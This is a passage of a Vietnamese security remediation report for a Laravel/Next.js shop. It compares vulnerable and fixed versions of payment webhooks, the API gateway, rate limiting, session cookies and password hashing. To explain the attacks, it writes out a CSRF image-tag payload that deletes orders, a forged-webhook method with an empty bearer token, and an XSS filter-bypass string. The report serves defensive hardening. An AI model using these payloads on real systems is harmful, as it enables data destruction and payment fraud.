* **Ở V2:** Đăng nhập $\rightarrow$ `session()->regenerate()` cấp Session ID mới $\rightarrow$ Cấp JWT; Đăng xuất $\rightarrow$ `tokenService->revokeToken()` đưa `jti` vào danh sách đen $\rightarrow$ `session()->flush()` & `regenerateToken()` $\rightarrow$ Cả Session lẫn JWT đều bị vô hiệu hóa tức thì.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Services/Security/TokenSecurityService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php):**
  * **Nội dung thay đổi:** Trong `#region Xác thực Chữ ký, Hạn dùng & Kiểm tra Danh sách Thu hồi (Token Blacklist)`, thêm hàm `revokeToken(?string $token)`, `isTokenRevoked(string $jti)` và kiểm tra trong `verifyToken()`. Đặt thời hạn mặc định cho Admin Token là `43200s` (12 giờ).
  * **Lý do:** Đảm bảo khả năng thu hồi tức thời đối với Stateless JWT khi người dùng chủ động đăng xuất.
* **[`app/Http/Controllers/AuthController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AuthController.php) & [`app/Http/Controllers/AdminController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AdminController.php):**
  * **Nội dung thay đổi:** Gọi `$request->session()->regenerate()` trong `ApiDangNhap()`, `ApiDangKy()`, `DangNhapAdmin()`; gọi `$this->tokenService->revokeToken(...)` và `regenerateToken()` trong `DangXuat()`, `ApiDangXuat()`, `QuanLyAdmin()`.
  * **Lý do:** Triệt tiêu hoàn toàn nguy cơ Session Fixation và tái sử dụng Token cũ sau khi kết thúc phiên.

---

## Vấn Đề 10 (Mở Rộng): Lỗ Hổng Logic Cổng Thanh Toán Tự Động & Xác Thực Webhook SePay (`PaymentService`)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. Trong [`PaymentService::KiemTraThanhToan()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/PaymentService.php), nếu biến `SEPAY_API_TOKEN=mock`, bất kỳ ai gọi `/api?action=check_payment&order_id=X` đều tự động chuyển trạng thái đơn hàng `X` sang `Completed` (Đã thanh toán) mà không kiểm tra môi trường.<br>2. `XuLyWebhookSePay()` gọi trực tiếp hàm `env('SEPAY_API_TOKEN')` (sẽ trả về `null` khi chạy `php artisan config:cache`), không kiểm tra token rỗng và so sánh bằng toán tử `!==`.<br>3. Lộ `$e->getMessage()` khi kết nối SePay thất bại. | **Phương pháp giải quyết ở V2:**<br>1. Khóa chặt chế độ `mock` trong [`PaymentService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/PaymentService.php#L27): chỉ cho phép hoạt động khi `app()->environment(['local', 'testing'])`, tuyệt đối chặn đứng trên môi trường `production`.<br>2. Khai báo `services.sepay.token` trong [`config/services.php`](file:///c:/xampp/htdocs/kkm_clean/config/services.php#L36), kiểm tra bắt buộc `!empty($configuredToken)` và đối chiếu chữ ký Webhook bằng hàm hằng số thời gian **`hash_equals()`**.<br>3. Ẩn thông báo lỗi kết nối nội bộ Guzzle. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Nếu cấu hình nhầm `SEPAY_API_TOKEN=mock` hoặc chưa cấu hình `SEPAY_API_TOKEN` (hoặc khi bật `config:cache` làm `env()` trả về `null`), kẻ tấn công có thể gọi API hoặc gửi Webhook giả với `Authorization: Bearer ` rỗng để tự xác nhận đơn hàng đã thanh toán mà không cần chuyển tiền.<br>• Dùng Timing Attack để dò `SEPAY_API_TOKEN` trên endpoint `/api?action=sepay_webhook`. | **Cách V2 ngăn chặn:**<br>• Trên môi trường Production, chế độ `mock` bị khóa cứng (`403 Forbidden`).<br>• Nếu máy chủ chưa cấu hình `SEPAY_API_TOKEN` (chuỗi rỗng), `XuLyWebhookSePay()` lập tức từ chối mọi yêu cầu (`401 Unauthorized`).<br>• Hàm `hash_equals($configuredToken, $providedToken)` ngăn chặn hoàn toàn việc dò khóa Webhook qua thời gian phản hồi. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao giới hạn `mock` theo `app()->environment(['local', 'testing'])` thay vì xóa hẳn?** Để giữ nguyên sự tiện lợi khi chạy kiểm thử tự động (`PHPUnit`) và phát triển ở máy cục bộ không có tài khoản ngân hàng thật, nhưng đảm bảo an toàn tài chính tuyệt đối khi triển khai lên máy chủ Production.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn tích hợp cổng thanh toán (Payment Gateway Security)**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Gọi Webhook SePay $\rightarrow$ Đọc `env()` trực tiếp và so sánh `!==` (không kiểm tra rỗng) $\rightarrow$ Tự động duyệt đơn `Completed`.
* **Ở V2:** Gọi Webhook SePay $\rightarrow$ Đọc khóa qua `config('services.sepay.token')` $\rightarrow$ Kiểm tra khóa khác rỗng & đối chiếu hằng số thời gian bằng `hash_equals()` $\rightarrow$ Kiểm tra số tiền `amount >= total_amount` $\rightarrow$ Duyệt đơn an toàn.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`config/services.php`](file:///c:/xampp/htdocs/kkm_clean/config/services.php):**
  * **Nội dung thay đổi:** Bổ sung `#region Cấu hình Cổng Thanh toán & Xác thực Webhook SePay` với `'sepay' => ['token' => env('SEPAY_API_TOKEN')]`.
  * **Lý do:** Đảm bảo ứng dụng vẫn đọc được khóa SePay khi tối ưu hóa hiệu năng bằng lệnh `php artisan config:cache` trên Production.
* **[`app/Services/PaymentService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/PaymentService.php) & [`app/Http/Controllers/PaymentController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/PaymentController.php):**
  * **Nội dung thay đổi:** Tổ chức thành các phân vùng `#region`; thêm kiểm tra `if (!app()->environment(['local', 'testing']))` cho nhánh `mock`; thêm kiểm tra `!empty($configuredToken)` và `hash_equals($configuredToken, $providedToken)` trong `XuLyWebhookSePay()`.
  * **Lý do:** Chặn đứng nguy cơ gian lận thanh toán đơn hàng và dò khóa Webhook ngân hàng.

---

## Vấn Đề 11 (Mở Rộng - KKM-SEC-01): Cho Phép Thao Tác Biến Đổi Dữ Liệu Qua Phương Thức HTTP `GET` Trên API Gateway (`ApiController`)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>Trong [`routes/web.php`](file:///c:/xampp/htdocs/kkm_clean/routes/web.php#L52), route `/api` được khai báo bằng `Route::match(['get', 'post'], '/api', [ApiController::class, 'XuLyYeuCauApi'])`. Bên trong [`ApiController::XuLyYeuCauApi()`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/ApiController.php), hệ thống thực thi các thao tác làm biến đổi dữ liệu (`checkout`, `login`, `register`, `sepay_webhook`, `admin_status`, `admin_order_delete`, `admin_customer_delete`) mà **không kiểm tra phương thức HTTP có phải là `POST` hay không**. | **Phương pháp giải quyết ở V2:**<br>Bổ sung chốt chặn kiểm tra danh sách **`$postOnlyActions`** kết hợp **`!$request->isMethod('post')`** ngay đầu hàm [`ApiController::XuLyYeuCauApi()`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/ApiController.php#L29-L41). Nếu bất kỳ action ghi/xóa dữ liệu nào được gọi qua phương thức `GET`, máy chủ từ chối ngay với mã **`405 Method Not Allowed`**. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Kẻ tấn công chỉ cần chèn một thẻ hình ảnh vô hại `<img src="http://domain-web/api?action=admin_order_delete&order_id=5">` vào bình luận, email hoặc diễn đàn bên ngoài. Khi Admin đang đăng nhập vô tình tải trang chứa ảnh đó, trình duyệt tự động gửi request `GET` kèm Session Cookie và xóa vĩnh viễn đơn hàng.<br>• Trình duyệt Pre-fetching hoặc trình thu thập dữ liệu (Web Crawler) vô tình kích hoạt thao tác xóa khi quét link. | **Cách V2 ngăn chặn:**<br>• Mọi request `GET` gọi vào `checkout`, `login`, `register`, `sepay_webhook`, `admin_status`, `admin_order_delete`, `admin_customer_delete` đều bị chặn đứng ngay ở cửa ngõ với mã lỗi `405 Method Not Allowed` trước khi chạm tới tầng dịch vụ hay Database.<br>• Đảm bảo tuân thủ tuyệt đối chuẩn RFC 9110 (HTTP `GET` chỉ dùng để đọc dữ liệu an toàn). |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao kiểm tra `$postOnlyActions` trong `ApiController` thay vì đổi `Route::match(['get', 'post'])` thành `Route::post()`?** Vì endpoint `/api` là một API Gateway đa năng vừa phục vụ các action truy vấn đọc dữ liệu qua `GET` (`products`, `product`, `order_history`, `check_payment`), vừa phục vụ các action ghi dữ liệu qua `POST`. Phân tách rõ ràng `$postOnlyActions` ngay tại bộ điều phối giúp giữ nguyên kiến trúc Gateway thống nhất đồng thời khóa chặt 100% các thao tác biến đổi trạng thái.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn kiến trúc REST/API Gateway**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Gửi `GET /api?action=admin_order_delete&order_id=5` $\rightarrow$ `ApiController` chấp nhận và gọi thẳng `orderService->XoaDonHang(5)` $\rightarrow$ Mất dữ liệu đơn hàng.
* **Ở V2:** Gửi `GET /api?action=admin_order_delete&order_id=5` $\rightarrow$ `ApiController` phát hiện `in_array($action, $postOnlyActions)` nhưng `!$request->isMethod('post')` $\rightarrow$ Ngắt ngay lập tức và trả về `405 Method Not Allowed`.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Http/Controllers/ApiController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/ApiController.php):**
  * **Nội dung thay đổi:** Trong `#region Điều phối Yêu cầu API Gateway (Chặn Thao tác Biến đổi Dữ liệu qua HTTP GET - KKM-SEC-01)`, thêm mảng `$postOnlyActions` và kiểm tra `!$request->isMethod('post')` trả về HTTP `405`.
  * **Lý do:** Triệt tiêu hoàn toàn nguy cơ CSRF qua thẻ `<img>`/`<a>` và ngăn chặn việc biến đổi dữ liệu ngoài ý muốn qua phương thức `GET`.

---

## Vấn Đề 12 (Mở Rộng - KKM-SEC-02): Khóa Rate Limit Dùng Chung Gây Khóa Nhầm Đăng Nhập / DoS (`RateLimitApi`)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>Trong [`app/Http/Middleware/RateLimitApi.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Middleware/RateLimitApi.php), khóa bộ đếm Rate Limit được ghép theo công thức: `$key = 'api_rate_limit:' . $ip . ':' . ($request->route()?->getName() ?? $request->path())`. Toàn bộ các action trên `/api` dùng chung duy nhất một bộ đếm `api_rate_limit:<ip>:api`, nhưng khi gặp `action=login` hoặc `register` thì hạ ngưỡng `$maxAttempts` từ `60` xuống `10`. | **Phương pháp giải quyết ở V2:**<br>Chuẩn hóa và **phân tách khóa Rate Limit theo từng `$action` riêng biệt** trong [`RateLimitApi.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Middleware/RateLimitApi.php#L20-L28):<br>`$key = 'api_rate_limit:' . $ip . ':' . ($request->route()?->getName() ?? $request->path()) . ':' . $action;` |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **Unintended Account Lockout / DoS:** Một khách hàng bình thường chỉ cần xem danh sách hoặc chi tiết sản phẩm (`GET /api?action=products`) 10 lần là bộ đếm chung đạt mốc 10. Ngay sau đó, khi khách hàng bấm Đăng nhập (`POST /api?action=login`), hệ thống áp ngưỡng 10 vào bộ đếm chung và lập tức khóa chức năng đăng nhập (`429 Too Many Requests`) dù khách hàng chưa từng nhập sai mật khẩu lần nào!<br>• Trong mạng văn phòng/trường học/quán cafe dùng chung IP NAT, một người lướt xem sản phẩm sẽ làm khóa đăng nhập của tất cả người khác. | **Cách V2 ngăn chặn:**<br>• Bộ đếm của `products` (`api_rate_limit:<ip>:api:products` – 60 lần/phút) và bộ đếm của `login` (`api_rate_limit:<ip>:api:login` – 10 lần/phút) được tách thành các vùng nhớ hoàn toàn độc lập.<br>• Việc lướt xem sản phẩm không bao giờ ảnh hưởng đến hạn ngạch đăng nhập/đăng ký, đồng thời kẻ tấn công vẫn bị giới hạn đúng 10 lần thử mật khẩu/phút. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao phải làm sạch `$action` bằng `preg_replace('/[^a-z0-9_-]/', '', ...)` trước khi nối vào `$key`?** Để ngăn kẻ tấn công truyền hàng ngàn chuỗi `action` rác ngẫu nhiên nhằm làm phình bộ nhớ Cache của Rate Limiter.<br>• **Tính chất:** Giải pháp **lâu dài, đảm bảo đồng thời tính An toàn (Security) và tính Sẵn sàng (Availability)**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Gọi `action=products` 10 lần $\rightarrow$ `api_rate_limit:<ip>:api = 10` $\rightarrow$ Gọi `action=login` $\rightarrow$ Bị chặn `429 Too Many Requests` ngay lập tức.
* **Ở V2:** Gọi `action=products` 10 lần $\rightarrow$ `api_rate_limit:<ip>:api:products = 10/60` $\rightarrow$ Gọi `action=login` $\rightarrow$ Kiểm tra trên bucket riêng `api_rate_limit:<ip>:api:login = 1/10` $\rightarrow$ Đăng nhập thành công mượt mà.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Http/Middleware/RateLimitApi.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Middleware/RateLimitApi.php):**
  * **Nội dung thay đổi:** Đóng gói trong `#region Giới hạn Tần suất Gọi API Phân tách theo Action (Chống Brute-Force & DoS - KKM-SEC-02)`. Trích xuất, làm sạch `$action` và gắn vào cuối khóa `$key`.
  * **Lý do:** Xóa bỏ xung đột hạn ngạch giữa các API đọc dữ liệu công khai và các API xác thực nhạy cảm.

---

## Vấn Đề 13 (Mở Rộng - KKM-SEC-04 & KKM-SEC-05): Rò Rỉ Thông Tin Qua Debug Mode & Thiếu Cờ `Secure` Trên Session Cookie

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. **`KKM-SEC-04`:** File [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env) để `APP_DEBUG=true` và [`config/app.php`](file:///c:/xampp/htdocs/kkm_clean/config/app.php) đọc trực tiếp `(bool) env('APP_DEBUG', false)` không có cơ chế tự khóa khi chạy trên môi trường Production.<br>2. **`KKM-SEC-05`:** [`config/session.php`](file:///c:/xampp/htdocs/kkm_clean/config/session.php#L172) chỉ lấy `'secure' => env('SESSION_SECURE_COOKIE')` (mặc định `null`/`false` khi `.env` không khai báo), khiến Session Cookie không có cờ `Secure`. | **Phương pháp giải quyết ở V2:**<br>1. Chuyển `APP_DEBUG=false` trong [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env#L4) và bổ sung chốt khóa cứng trong [`config/app.php`](file:///c:/xampp/htdocs/kkm_clean/config/app.php#L42-L44): `env('APP_ENV', 'production') === 'production' ? false : (bool) env('APP_DEBUG', false)`.<br>2. Cập nhật [`config/session.php`](file:///c:/xampp/htdocs/kkm_clean/config/session.php#L172-L177) tự động bật cờ `Secure` khi `APP_ENV === 'production'` hoặc khi `APP_URL` bắt đầu bằng `https://`, đồng thời khai báo đầy đủ `SESSION_SECURE_COOKIE`, `SESSION_HTTP_ONLY=true`, `SESSION_SAME_SITE=lax` trong [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env#L35-L37). |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Gây lỗi ngoại lệ chưa bắt (Unhandled Exception) để Laravel hiển thị trang lỗi Ignition chứa toàn bộ Stack Trace, đường dẫn thư mục máy chủ và các biến môi trường nhạy cảm.<br>• Nghe lén (MitM) trên mạng không mã hóa để đánh cắp Session Cookie nếu người dùng truy cập qua giao thức HTTP. | **Cách V2 ngăn chặn:**<br>• Mọi lỗi phát sinh chỉ trả về thông báo chuẩn chung, tuyệt đối không bao giờ hiển thị Stack Trace hay biến môi trường.<br>• Khi chạy trên Production hoặc tên miền HTTPS, trình duyệt chỉ truyền gửi Cookie phiên qua kênh mã hóa TLS an toàn. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao dùng biểu thức điều kiện tự động theo `APP_ENV === 'production'` và `https://` trong `config/session.php` thay vì gán cứng `'secure' => true`?** Vì nếu gán cứng `true` khi lập trình viên đang chạy kiểm thử nội bộ ở `http://localhost:8080` (không có HTTPS), trình duyệt sẽ từ chối lưu Cookie làm hỏng tính năng đăng nhập ở local. Tự động kích hoạt theo môi trường/giao thức vừa giúp chạy local mượt mà, vừa đảm bảo an toàn tuyệt đối trên Production.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn cấu hình an ninh hệ thống (Security Hardening)**. |

### 2. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`config/app.php`](file:///c:/xampp/htdocs/kkm_clean/config/app.php), [`config/session.php`](file:///c:/xampp/htdocs/kkm_clean/config/session.php) & [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env):**
  * **Nội dung thay đổi:** Bổ sung `#region Khóa Cứng Chế độ Debug (Chống Rò rỉ Stack Trace trên Production - KKM-SEC-04)` trong `config/app.php`, `#region Cấu hình Cờ Bảo mật Cookie Phiên (Secure, HttpOnly, SameSite - KKM-SEC-05)` trong `config/session.php`, và cập nhật `.env`.
  * **Lý do:** Đảm bảo an toàn mặc định (Secure by Default) ngay cả khi quản trị viên triển khai thiếu biến môi trường.

---

## Vấn Đề 14 (Mở Rộng - KKM-SEC-10): Chấp Nhận Thuật Toán Băm Mật Khẩu Yếu Plain-Text / MD5 (`UserService`)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>Trong [`UserService::KiemTraMatKhau()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/UserService.php), sau khi kiểm tra `Hash::check()` không khớp, hệ thống có nhánh fallback kiểm tra mật khẩu dạng văn bản thuần hoặc băm MD5:<br>`if ($user->password === $password || $user->password === md5($password))` | **Phương pháp giải quyết ở V2:**<br>**Loại bỏ hoàn toàn nhánh so sánh Plain-Text và MD5** trong [`UserService::KiemTraMatKhau()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/UserService.php#L50-L69). Chỉ chấp nhận định dạng băm mật khẩu chuẩn công nghiệp qua `Hash::check($password, $user->password)` và tự động nâng cấp độ khó vòng băm qua `Hash::needsRehash()`. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Thuật toán MD5 không có Salt và đã bị phá vỡ hoàn toàn (tra cứu ngược qua Rainbow Table trong vài mili-giây).<br>• Ngoài ra, toán tử `===` khi so sánh trực tiếp `$user->password === $password` tạo ra rủi ro Timing Side-Channel nếu trong DB tồn tại bản ghi không phải Bcrypt. | **Cách V2 ngăn chặn:**<br>• Mọi tài khoản bắt buộc phải lưu trữ mật khẩu bằng thuật toán **Bcrypt** (`$2y$12$...`, có Salt ngẫu nhiên và hệ số chi phí tính toán `BCRYPT_ROUNDS=12`).<br>• Nếu chuỗi lưu trong DB không đúng định dạng Bcrypt/Argon2, hàm bắt ngoại lệ `RuntimeException` và từ chối xác thực ngay lập tức (`return false`). |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao xóa bỏ hẳn nhánh MD5/Plain-text thay vì giữ lại?** Toàn bộ dữ liệu khởi tạo trong `DatabaseSeeder.php`, Migration và các chức năng Đăng ký / Thêm khách hàng của dự án đều đã dùng `Hash::make()` (Bcrypt 100%). Việc giữ lại nhánh MD5/Plain-text không còn cần thiết và tạo ra điểm yếu mật mã học (OWASP A02: Cryptographic Failures).<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn mật mã học OWASP**. |

### 2. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Services/UserService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/UserService.php):**
  * **Nội dung thay đổi:** Cập nhật `#region Xác thực & Quản lý Tài khoản Khách hàng (Chuẩn hóa Mật khẩu Bcrypt - KKM-SEC-10)`, xóa nhánh `md5()` / plain-text và bổ sung `if (Hash::needsRehash($user->password))`.
  * **Lý do:** Đảm bảo 100% tài khoản người dùng và Admin chỉ được xác thực qua thuật toán băm một chiều có Salt an toàn.

---

## Bảng Tổng Hợp Chi Tiết Từng File Đã Thay Đổi & Giải Thích Lý Do Kỹ Thuật

| STT | Đường dẫn File | Trạng thái | Các `#region` đã bổ sung & Nội dung thay đổi cụ thể | Lý do thay đổi |
| :-: | :--- | :-: | :--- | :--- |
| 1 | [`blog-api/lib/auth.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/auth.js) | Thêm mới | • `#region Xác thực Server-to-Server qua Shared API Key (Chống BOLA & Timing Attack)`<br>• Hàm `safeCompareKeys()` và `verifyApiKey()`. | Bảo vệ các thao tác ghi dữ liệu bằng khóa bí mật và chống tấn công dò khóa qua thời gian phản hồi (`crypto.timingSafeEqual`). |
| 2 | [`blog-api/lib/sanitize.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/sanitize.js) | Thêm mới | • `#region Giải mã HTML Entities & Kiểm tra Giao thức Độc hại`<br>• `#region Khử trùng Nội dung HTML Đa Lớp (Chống Stored XSS & Nested Tag Bypass)`<br>• `#region Khử trùng Chuỗi Văn Bản Thuần & Đường Dẫn URL/Ảnh (Chống DOM XSS)` | Loại bỏ triệt để mã độc XSS (kể cả thẻ lồng nhau `<scr<script>ipt>`, sự kiện ngăn cách bằng `/` và mã hóa HTML Entity) trước khi lưu vào DB. |
| 3 | [`blog-api/lib/rateLimit.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/rateLimit.js) | Thêm mới | • `#region Cấu hình Bộ nhớ Lưu trữ Rate Limit & Chống Tràn RAM (FIFO Eviction)`<br>• `#region Kiểm tra & Áp dụng Giới hạn Tần suất Gọi API (Rate Limiting Middleware)` | Giới hạn tần suất gọi API theo IP thực tế từ Reverse Proxy và tự động giải phóng bộ nhớ theo cơ chế FIFO khi chạm ngưỡng 2000 IP. |
| 4 | [`blog-api/lib/mongodb.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/mongodb.js) | Cập nhật | • `#region Khởi tạo Biến Môi trường & Bộ nhớ Đệm Kết nối`<br>• `#region Kiểm tra Nhanh Socket Nội bộ`<br>• `#region Quản lý Connection Pool & Circuit Breaker cho Serverless MongoDB` | Giới hạn `maxPoolSize: 10`, `maxIdleTimeMS: 30000` chống tràn kết nối MongoDB Atlas và xóa `MONGODB_URI` khỏi `console.log`. |
| 5 | [`blog-api/lib/memoryStore.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/memoryStore.js) | Cập nhật | • `#region Khởi tạo Dữ liệu Dự phòng Trong Bộ nhớ`<br>• `#region Các Thao tác Truy vấn & Biến đổi Dữ liệu Dự phòng`<br>• Thêm hàm `sanitizePostOutput()`. | Ẩn trường nội bộ `_id`, `__v` ngay cả khi hệ thống chạy ở chế độ dự phòng không có MongoDB. |
| 6 | [`blog-api/next.config.mjs`](file:///c:/xampp/htdocs/kkm_clean/blog-api/next.config.mjs) | Thêm mới | • `#region Cấu hình Bảo mật HTTP Headers & Chính sách CORS`<br>• Tắt `poweredByHeader`, thêm `nosniff`, `DENY`, `Permissions-Policy`, chuẩn hóa CORS. | Chống trinh sát phiên bản framework, chống Clickjacking và sửa xung đột header CORS. |
| 7 | [`blog-api/models/BlogPost.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogPost.js) | Cập nhật | • `#region Định nghĩa Schema Bài viết Blog & Quy tắc Ràng buộc Dữ liệu`<br>• `#region Chuyển đổi Dữ liệu Đầu ra`<br>• `#region Chỉ mục Tìm kiếm Văn bản` | Bổ sung giới hạn `maxlength` cho các trường văn bản và tự động xóa `_id`, `__v` khi chuyển sang JSON. |
| 8 | [`blog-api/models/BlogImage.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogImage.js) | Cập nhật | • `#region Định nghĩa Schema Lưu trữ Hình ảnh Blog`<br>• `#region Ẩn Trường Nội bộ MongoDB (_id, __v) Khi Trả Về JSON` | Giới hạn `enum` chỉ cho phép MIME ảnh raster an toàn, kích thước tối đa 3MB và ẩn `_id`, `__v`. |
| 9 | [`blog-api/app/api/posts/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/route.js) | Cập nhật | • `#region Hàm Bổ trợ Chống NoSQL Injection & ReDoS`<br>• `#region API Lấy Danh sách & Tìm kiếm Bài viết (GET /api/posts)`<br>• `#region API Tạo Mới Bài viết có Xác thực & Khử trùng XSS (POST /api/posts)` | Chống NoSQL Injection (`$eq`), chống ReDoS (`escapeRegex`), giới hạn tần suất gọi, xác thực API Key, khử trùng XSS và ẩn `error.message`. |
| 10 | [`blog-api/app/api/posts/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/%5Bid%5D/route.js) | Cập nhật | • `#region API Lấy Chi tiết Bài viết theo ID hoặc Slug`<br>• `#region API Cập nhật Bài viết có Xác thực & Khử trùng XSS`<br>• `#region API Xóa Bài viết có Xác thực API Key` | Bảo vệ các thao tác chi tiết bài viết, đồng bộ biến `safeId` cho `memoryStore` và ẩn lỗi hệ thống. |
| 11 | [`blog-api/app/api/upload/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/upload/route.js) | Cập nhật | • `#region Cấu hình Giới hạn Kích thước & Kiểm định Chữ ký Nhị phân (Magic Bytes Inspection)`<br>• `#region API Tải Ảnh Lên MongoDB có Kiểm tra API Key & Magic Bytes` | Xác thực chữ ký nhị phân thực tế (`detectMimeFromMagicBytes`) để chặn đứng mọi file giả mạo đuôi ảnh hoặc file `.svg` chứa mã độc. |
| 12 | [`blog-api/app/api/images/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/images/%5Bid%5D/route.js) | Cập nhật | • `#region Cấu hình Danh sách Trắng Định dạng Ảnh & Chống Path Traversal`<br>• `#region API Phục vụ Hình ảnh An toàn từ MongoDB & Thư mục Tĩnh` | Vá triệt để lỗ hổng đọc file tùy ý (Path Traversal) bằng `path.basename()`, Regex whitelist, Directory Jail và CSP Sandbox header. |
| 13 | [`blog-api/app/api/seed/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/seed/route.js)<br>[`blog-api/app/api/seed-images/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/seed-images/route.js) | Cập nhật | • `#region API Khởi tạo Dữ liệu Mẫu có Bảo vệ API Key & Rate Limit`<br>• `#region API Đồng bộ Kho Ảnh Tĩnh vào MongoDB` | Xóa hàm `GET`, khóa quyền `POST` bằng API Key + Rate Limit 5 lần/phút và loại bỏ `.svg` khi đồng bộ ảnh. |
| 14 | [`app/Services/BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php) | Cập nhật | • `#region Cấu hình API, Xác thực Server-to-Server & Quản lý Cache Versioning`<br>• `#region Image Proxy & Chuẩn hóa Đường dẫn Ảnh (Ẩn 100% URL Backend API khỏi Trình duyệt)`<br>• `#region Bộ lọc Khử trùng Đa Lớp Chống Stored XSS & DOM XSS`<br>• `#region Truy vấn, Tìm kiếm & Kiểm định Toàn vẹn Dữ liệu Bài viết` | Thay thế `Cache::flush()` bằng Cache Versioning (`kkm_blog_cache_version`), ẩn 100% URL Vercel trên HTML, kiểm định `isValidPostObject()` và lọc XSS đa lớp. |
